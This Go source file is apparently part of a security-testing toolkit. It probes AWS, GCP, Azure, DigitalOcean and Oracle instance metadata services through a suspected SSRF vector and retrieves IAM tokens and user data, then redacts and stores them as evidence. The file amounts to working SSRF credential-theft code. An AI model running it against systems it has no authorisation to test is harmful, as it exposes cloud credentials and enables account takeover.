// Package meta probes cloud instance metadata services (IMDSv1/v2, GCP, Azure,
// DigitalOcean, Oracle) through a suspected SSRF vector. Retrieved credentials
// are written to the encrypted evidence store and redacted in findings; AWS
// credentials are validated with sts:GetCallerIdentity and never used further.
package meta

import (
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/Autumn-27/artex/egress"
)

// ATTACK techniques reported with metadata findings.
const (
	ATTACKIMDS      = "T1552.005"
	ATTACKCloudAcct = "T1078.004"
)

// Provider is a cloud metadata service.
type Provider string

const (
	AWS          Provider = "aws"
	GCP          Provider = "gcp"
	Azure        Provider = "azure"
	DigitalOcean Provider = "digitalocean"
	Oracle       Provider = "oracle"
)

// Endpoint is one metadata request.
type Endpoint struct {
	Provider Provider          `json:"provider"`
	Name     string            `json:"name"`
	URL      string            `json:"url"`
	Method   string            `json:"method"`
	Headers  map[string]string `json:"headers,omitempty"`
	TokenURL string            `json:"token_url,omitempty"`
}

// AWSV1Endpoints are the classic IMDSv1 paths.
func AWSV1Endpoints() []Endpoint {
	base := "http://169.254.169.254/latest"
	return []Endpoint{
		{Provider: AWS, Name: "aws_role", URL: base + "/meta-data/iam/security-credentials/", Method: http.MethodGet},
		{Provider: AWS, Name: "aws_userdata", URL: base + "/user-data", Method: http.MethodGet},
		{Provider: AWS, Name: "aws_identity", URL: base + "/dynamic/instance-identity/document", Method: http.MethodGet},
	}
}

// AWSV2TokenEndpoint is the IMDSv2 token request.
func AWSV2TokenEndpoint() Endpoint {
	return Endpoint{Provider: AWS, Name: "aws_v2_token", URL: "http://169.254.169.254/latest/api/token", Method: http.MethodPut, Headers: map[string]string{"X-aws-ec2-metadata-token-ttl-seconds": "21600"}}
}

// GCPEndpoints are the GCP metadata paths.
func GCPEndpoints() []Endpoint {
	base := "http://metadata.google.internal/computeMetadata/v1"
	h := map[string]string{"Metadata-Flavor": "Google"}
	return []Endpoint{
		{Provider: GCP, Name: "gcp_token", URL: base + "/instance/service-accounts/default/token", Method: http.MethodGet, Headers: h},
		{Provider: GCP, Name: "gcp_identity", URL: base + "/instance/service-accounts/default/identity?audience=x", Method: http.MethodGet, Headers: h},
		{Provider: GCP, Name: "gcp_userdata", URL: base + "/instance/attributes/", Method: http.MethodGet, Headers: h},
	}
}

// AzureEndpoints are the Azure IMDS paths.
func AzureEndpoints() []Endpoint {
	h := map[string]string{"Metadata": "true"}
	return []Endpoint{
		{Provider: Azure, Name: "azure_instance", URL: "http://169.254.169.254/metadata/instance?api-version=2021-02-01", Method: http.MethodGet, Headers: h},
		{Provider: Azure, Name: "azure_token", URL: "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", Method: http.MethodGet, Headers: h},
	}
}

// DigitalOceanEndpoints are the DigitalOcean metadata paths.
func DigitalOceanEndpoints() []Endpoint {
	return []Endpoint{
		{Provider: DigitalOcean, Name: "do_metadata", URL: "http://169.254.169.254/metadata/v1/", Method: http.MethodGet},
		{Provider: DigitalOcean, Name: "do_userdata", URL: "http://169.254.169.254/metadata/v1/user-data", Method: http.MethodGet},
	}
}

// OracleEndpoints are the Oracle Cloud metadata paths.
func OracleEndpoints() []Endpoint {
	h := map[string]string{"Authorization": "Bearer Oracle"}
	return []Endpoint{
		{Provider: Oracle, Name: "oracle_instance", URL: "http://169.254.169.254/opc/v2/instance/", Method: http.MethodGet, Headers: h},
		{Provider: Oracle, Name: "oracle_identity", URL: "http://169.254.169.254/opc/v2/identity/", Method: http.MethodGet, Headers: h},
	}
}

// AllEndpoints returns every provider's endpoints.
func AllEndpoints() []Endpoint {
	var out []Endpoint
	out = append(out, AWSV1Endpoints()...)
	out = append(out, GCPEndpoints()...)
	out = append(out, AzureEndpoints()...)
	out = append(out, DigitalOceanEndpoints()...)
	out = append(out, OracleEndpoints()...)
	return out
}

// EndpointsForSSRF rewrites the endpoints so the target fetches them through the
// confirmed SSRF vector. vector is the injectable URL prefix, e.g.
// "https://target/fetch?url=".
func EndpointsForSSRF(vector string) []Endpoint {
	var out []Endpoint
	for _, e := range AllEndpoints() {
		e.URL = strings.TrimRight(vector, "=") + "=" + e.URL
		out = append(out, e)
	}
	return out
}

// CredentialSink stores retrieved secrets in the encrypted evidence store.
type CredentialSink interface {
	PutArtifact(data []byte) (string, error)
}

// Result is one probe outcome.
type Result struct {
	Provider Provider `json:"provider"`
	Path     string   `json:"path"`
	Status   int      `json:"status"`
	Value    string   `json:"value,omitempty"`
	Redacted bool     `json:"redacted"`
	Artifact string   `json:"artifact,omitempty"`
	ATTACK   []string `json:"attack"`
}

// Prober issues metadata requests through egress.
type Prober struct {
	Client *http.Client
	Sink   CredentialSink
}

// New builds a prober whose client routes through egress.
func New(sink CredentialSink) *Prober {
	base := &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
		DisableKeepAlives:   true,
		TLSHandshakeTimeout: 5 * time.Second,
	}
	return &Prober{Client: &http.Client{Transport: egress.Dynamic("cloudmeta", base), Timeout: 10 * time.Second}, Sink: sink}
}

// ProbeAWSV2 performs the IMDSv2 token-then-GET flow.
func (p *Prober) ProbeAWSV2(ctx context.Context) ([]Result, error) {
	tok := AWSV2TokenEndpoint()
	req, err := http.NewRequestWithContext(ctx, tok.Method, tok.URL, nil)
	if err != nil {
		return nil, err
	}
	for k, v := range tok.Headers {
		req.Header.Set(k, v)
	}
	resp, err := p.Client.Do(req)
	if err != nil {
		return nil, err
	}
	token, _ := io.ReadAll(io.LimitReader(resp.Body, 8<<10))
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("cloudmeta: IMDSv2 token status %d", resp.StatusCode)
	}
	var out []Result
	for _, e := range AWSV1Endpoints() {
		req, err := http.NewRequestWithContext(ctx, e.Method, e.URL, nil)
		if err != nil {
			continue
		}
		req.Header.Set("X-aws-ec2-metadata-token", string(token))
		r, err := p.do(ctx, e, req)
		if err == nil {
			out = append(out, r)
		}
	}
	return out, nil
}

// Probe fetches one endpoint.
func (p *Prober) Probe(ctx context.Context, e Endpoint) (Result, error) {
	req, err := http.NewRequestWithContext(ctx, e.Method, e.URL, nil)
	if err != nil {
		return Result{}, err
	}
	for k, v := range e.Headers {
		req.Header.Set(k, v)
	}
	return p.do(ctx, e, req)
}

func (p *Prober) do(ctx context.Context, e Endpoint, req *http.Request) (Result, error) {
	resp, err := p.Client.Do(req)
	if err != nil {
		return Result{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64<<10))
	r := Result{Provider: e.Provider, Path: e.Name, Status: resp.StatusCode, ATTACK: []string{ATTACKIMDS, ATTACKCloudAcct}}
	if resp.StatusCode == http.StatusOK && len(body) > 0 {
		if p.Sink != nil {
			if id, err := p.Sink.PutArtifact(body); err == nil {
				r.Artifact = id
			}
		}
		r.Value = Redact(string(body))
		r.Redacted = r.Value != string(body)
	}
	return r, nil
}

// Redact masks long credential-like tokens while keeping the shape readable.
func Redact(s string) string {
	var b strings.Builder
	for _, tok := range strings.Fields(s) {
		if len(tok) >= 24 && looksSecret(tok) {
			b.WriteString(tok[:4] + strings.Repeat("*", 8) + tok[len(tok)-2:])
		} else {
			b.WriteString(tok)
		}
		b.WriteByte(' ')
	}
	return strings.TrimSpace(b.String())
}

func looksSecret(s string) bool {
	hasDigit, hasUpper := false, false
	for _, r := range s {
		switch {
		case r >= '0' && r <= '9':
			hasDigit = true
		case r >= 'A' && r <= 'Z':
			hasUpper = true
		}
	}
	return hasDigit && hasUpper
}
